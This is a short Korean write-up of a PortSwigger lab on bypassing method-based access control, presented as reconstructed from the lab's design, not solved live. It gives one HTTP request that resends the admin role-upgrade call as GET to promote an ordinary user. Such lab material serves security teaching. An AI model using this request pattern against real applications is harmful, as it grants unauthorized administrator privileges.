# 우회할 수 있는 메서드 기반 접근 통제

- 원문: [Lab](https://portswigger.net/web-security/access-control/lab-method-based-access-control-can-be-circumvented)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

메서드 기반 접근 통제를 우회.

## 풀이

관리자 승격 요청이 POST에만 접근 통제를 적용한다. Burp에서 메서드를 GET으로 바꾸고 파라미터를 쿼리스트링으로 옮겨 보낸다.

```
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
```

## 포인트

- 접근 통제가 특정 메서드(POST)에만 걸려 있어, 다른 메서드로는 검사되지 않는 결함.
